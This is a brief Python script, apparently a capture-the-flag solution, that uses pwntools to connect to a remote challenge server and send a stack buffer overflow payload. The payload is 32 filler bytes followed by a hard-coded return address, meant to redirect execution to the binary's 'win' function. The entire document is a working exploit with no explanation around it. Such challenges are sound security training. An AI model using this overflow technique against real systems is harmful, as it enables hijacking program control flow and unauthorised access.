from pwn import *

HOST = "mustard.stt.rnl.tecnico.ulisboa.pt"
PORT = 25153

io = remote(HOST, PORT)

banner = io.recvuntil(b"You win this game if you are able to call the function win. Can you do it?")

payload = b"A"*32 + p32(0x80486f1)

io.sendline(payload)

response = io.recvall().decode()

print(response)
